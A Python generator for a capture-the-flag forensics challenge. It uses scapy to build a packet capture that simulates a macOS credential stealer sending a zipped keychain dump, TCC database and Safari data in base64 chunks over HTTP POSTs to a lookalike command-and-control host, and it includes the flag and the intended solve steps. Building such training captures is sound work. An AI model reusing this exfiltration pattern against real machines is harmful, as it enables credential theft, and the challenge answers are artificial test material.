#!/usr/bin/env python3
"""
Generator for the forensics challenge "keychain-crumbs".

Builds a packet capture modelling the network footprint of a macOS-stealer
incident. All host data, credentials and identifiers below are synthetic.

Output: dist/capture.pcap   -- the only file handed to players.

Intended solve:
  1. Notice HTTP POSTs to the C2 host among decoy traffic.
  2. Reassemble the base64 `part` fields ordered by `id`.
  3. base64-decode the concatenation -> a ZIP archive.
  4. Unzip -> a keychain dump; one item's secret is a base64 blob.
  5. base64-decode that blob -> the flag.
"""
import base64, io, json, os, plistlib, random, sqlite3, tempfile, zipfile
from scapy.all import (Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw, wrpcap)

# ---- Configurable -----------------------------------------------------------
FLAG = "InIt{k3ych4in_crumbs_l34k3d_0v3r_pl41n_http}"  # change freely
C2_IP = "185.199.111.153"
C2_HOST = "update.icloud-sync.cc"
VICTIM_IP = "192.168.1.24"
CHUNK_SIZE = 48          # base64 chars per exfil POST -> forces reassembly
SEED = 1337
# -----------------------------------------------------------------------------

random.seed(SEED)
OUT = os.path.join(os.path.dirname(__file__), "dist")
os.makedirs(OUT, exist_ok=True)


def keychain_dump_text() -> str:
    """Mimic the output of `security dump-keychain -d` on macOS.

    Real stealers read ~/Library/Keychains/login.keychain-db. The flag hides in
    a `genp` (generic password) item whose secret `data:` field is base64 --
    exactly how a real dumped secret looks. Players learn to read this format.
    """
    b64flag = base64.b64encode(FLAG.encode()).decode()
    return f'''keychain: "/Users/mreid/Library/Keychains/login.keychain-db"
version: 512

class: "inet"
attributes:
    "acct"<blob>="mreid"
    "srvr"<blob>="github.com"
    "ptcl"<uint32>="htps"
data:
"hunter2!"

class: "inet"
attributes:
    "acct"<blob>="m.reid"
    "srvr"<blob>="mail.proton.me"
    "ptcl"<uint32>="htps"
data:
"Tr0ub4dour&3"

class: "genp"
attributes:
    0x00000007 <blob>="iCloud Recovery"
    "acct"<blob>="mreid@icloud.com"
    "svce"<blob>="AuthToken"
data:
"correct horse battery staple"

class: "genp"
attributes:
    0x00000007 <blob>="backup-key"
    "acct"<blob>="mreid"
    "svce"<blob>="backup-key"
data:
"{b64flag}"

class: "genp"
attributes:
    0x00000007 <blob>="Wi-Fi"
    "acct"<blob>="tanvoro-guest"
    "svce"<blob>="AirPort"
data:
"coffee-morning"
'''


def tcc_db_bytes() -> bytes:
    """A real SQLite file with the macOS TCC (privacy) schema.

    ~/Library/Application Support/com.apple.TCC/TCC.db records which apps were
    granted Full Disk Access / Screen Recording / Accessibility -- exactly what
    a stealer probes to know what it can reach. Players can open it with
    `sqlite3 TCC.db 'select service,client,auth_value from access;'`.
    """
    fd, path = tempfile.mkstemp(suffix=".db")
    os.close(fd)
    try:
        con = sqlite3.connect(path)
        con.execute("""CREATE TABLE access (
            service TEXT, client TEXT, client_type INTEGER,
            auth_value INTEGER, auth_reason INTEGER, indirect_object_identifier TEXT,
            last_modified INTEGER)""")
        rows = [
            ("kTCCServiceSystemPolicyAllFiles", "com.apple.Terminal", 0, 2, 3, "UNUSED", 1758446523),
            ("kTCCServiceScreenCapture", "com.appvault.helper", 0, 2, 4, "UNUSED", 1758446540),
            ("kTCCServiceAccessibility", "com.appvault.helper", 0, 2, 4, "UNUSED", 1758446541),
            ("kTCCServiceSystemPolicyDesktopFolder", "com.apple.Safari", 0, 2, 3, "UNUSED", 1758440001),
        ]
        con.executemany("INSERT INTO access VALUES (?,?,?,?,?,?,?)", rows)
        con.commit(); con.close()
        return open(path, "rb").read()
    finally:
        os.remove(path)


def finder_plist_bytes() -> bytes:
    """A real macOS *binary* property list (com.apple.finder.plist)."""
    data = {
        "FXRecentFolders": [
            {"name": "Downloads", "file-bookmark": b"bookmarkdata-fake-01"},
            {"name": "keys", "file-bookmark": b"bookmarkdata-fake-02"},
        ],
        "NSNavLastRootDirectory": "~/Downloads",
        "ShowPathbar": True,
        "_FXShowPosixPathInTitle": True,
    }
    return plistlib.dumps(data, fmt=plistlib.FMT_BINARY)


def build_stolen_zip() -> bytes:
    """Simulated macOS stealer haul, laid out like a real Mac home dir.

    The flag lives base64'd inside the Keychain dump's `backup-key` genp item.
    """
    safari = {
        "collected_at": "2026-09-21T11:42:03Z",
        "logins": [
            {"site": "aws.amazon.com", "user": "mreid", "password": "S3cur3-Cl0ud"},
        ],
        "cookies": [
            {"domain": ".slack.com", "name": "d", "value": "xoxd-FAKE-000111"},
        ],
    }
    sysinfo = ("ProductName: macOS\nProductVersion: 15.2\nBuildVersion: 24C101\n"
               "Model Identifier: MacBookPro18,3\nChip: Apple M1 Pro\n"
               "Serial Number (system): C02G8140Q6L7\nComputerName: MARCUS-MBP\nUser: mreid\n")
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("exfil/system_profiler.txt", sysinfo)
        z.writestr("exfil/Library/Keychains/keychain_dump.txt", keychain_dump_text())
        z.writestr("exfil/Library/Application Support/com.apple.TCC/TCC.db", tcc_db_bytes())
        z.writestr("exfil/Library/Preferences/com.apple.finder.plist", finder_plist_bytes())
        z.writestr("exfil/Safari/browsing_data.json", json.dumps(safari, indent=2))
    return buf.getvalue()


# ---- TCP/HTTP crafting helpers ---------------------------------------------
def tcp_http_exchange(pkts, sport, request: bytes, response: bytes):
    """Emit one full TCP connection (handshake, req, resp, teardown) so
    Wireshark's HTTP dissector and 'Follow HTTP Stream' work cleanly."""
    cip, sip = VICTIM_IP, C2_IP
    cseq, sseq = random.randint(1000, 9_000_000), random.randint(1000, 9_000_000)
    eth = Ether()
    # handshake
    pkts.append(eth / IP(src=cip, dst=sip) / TCP(sport=sport, dport=80, flags="S", seq=cseq))
    pkts.append(eth / IP(src=sip, dst=cip) / TCP(sport=80, dport=sport, flags="SA", seq=sseq, ack=cseq + 1))
    cseq += 1
    pkts.append(eth / IP(src=cip, dst=sip) / TCP(sport=sport, dport=80, flags="A", seq=cseq, ack=sseq + 1))
    sseq += 1
    # request
    pkts.append(eth / IP(src=cip, dst=sip) / TCP(sport=sport, dport=80, flags="PA", seq=cseq, ack=sseq) / Raw(request))
    cseq += len(request)
    pkts.append(eth / IP(src=sip, dst=cip) / TCP(sport=80, dport=sport, flags="A", seq=sseq, ack=cseq))
    # response
    pkts.append(eth / IP(src=sip, dst=cip) / TCP(sport=80, dport=sport, flags="PA", seq=sseq, ack=cseq) / Raw(response))
    sseq += len(response)
    pkts.append(eth / IP(src=cip, dst=sip) / TCP(sport=sport, dport=80, flags="A", seq=cseq, ack=sseq))
    # teardown
    pkts.append(eth / IP(src=cip, dst=sip) / TCP(sport=sport, dport=80, flags="FA", seq=cseq, ack=sseq))
    pkts.append(eth / IP(src=sip, dst=cip) / TCP(sport=80, dport=sport, flags="FA", seq=sseq, ack=cseq + 1))
    pkts.append(eth / IP(src=cip, dst=sip) / TCP(sport=sport, dport=80, flags="A", seq=cseq + 1, ack=sseq + 1))


def http_post(part_id: int, chunk: str) -> bytes:
    body = json.dumps({"id": part_id, "part": chunk}).encode()
    return (f"POST /api/collect HTTP/1.1\r\nHost: {C2_HOST}\r\n"
            f"User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)\r\n"
            f"Content-Type: application/json\r\nContent-Length: {len(body)}\r\n"
            f"Connection: close\r\n\r\n").encode() + body


def http_ok() -> bytes:
    b = b'{"status":"ok"}'
    return (b"HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: application/json\r\n"
            b"Content-Length: %d\r\nConnection: close\r\n\r\n" % len(b)) + b


def dns_query(pkts, qname, rdata):
    eth = Ether()
    txid = random.randint(0, 65535)
    pkts.append(eth / IP(src=VICTIM_IP, dst="192.168.1.1") / UDP(sport=random.randint(1024, 65535), dport=53)
                / DNS(id=txid, rd=1, qd=DNSQR(qname=qname)))
    pkts.append(eth / IP(src="192.168.1.1", dst=VICTIM_IP) / UDP(sport=53, dport=random.randint(1024, 65535))
                / DNS(id=txid, qr=1, rd=1, ra=1, qd=DNSQR(qname=qname),
                      an=DNSRR(rrname=qname, ttl=300, rdata=rdata)))


def decoy_http_get(pkts, sport, host, path):
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
           f"User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)\r\n"
           f"Accept: */*\r\nConnection: close\r\n\r\n").encode()
    resp = (b"HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: text/html\r\n"
            b"Content-Length: 13\r\nConnection: close\r\n\r\nHello, world!")
    # reuse exchange but to a benign IP
    global C2_IP
    real = C2_IP
    C2_IP = "93.184.216.34"
    tcp_http_exchange(pkts, sport, req, resp)
    C2_IP = real


def main():
    blob = build_stolen_zip()
    b64 = base64.b64encode(blob).decode()
    chunks = [b64[i:i + CHUNK_SIZE] for i in range(0, len(b64), CHUNK_SIZE)]

    pkts = []
    # some benign noise first
    dns_query(pkts, "github.com", "140.82.121.4")
    decoy_http_get(pkts, 51001, "example.com", "/")
    dns_query(pkts, "ocsp.apple.com", "17.253.5.203")

    # one DNS lookup of the C2 host, then the exfil POSTs (order deliberately shuffled)
    dns_query(pkts, C2_HOST, C2_IP)
    order = list(range(len(chunks)))
    random.shuffle(order)          # players MUST sort by id, not by packet order
    sport = 52000
    for idx in order:
        tcp_http_exchange(pkts, sport, http_post(idx, chunks[idx]), http_ok())
        sport += 1
        if random.random() < 0.25:      # sprinkle decoys between exfil calls
            decoy_http_get(pkts, sport, "www.apple.com", "/support")
            sport += 1

    dns_query(pkts, "www.icloud.com", "17.253.144.10")

    out = os.path.join(OUT, "capture.pcap")
    wrpcap(out, pkts)
    print(f"[+] wrote {out}  ({len(pkts)} packets, {len(chunks)} exfil chunks)")
    print(f"[+] flag = {FLAG}")


if __name__ == "__main__":
    main()
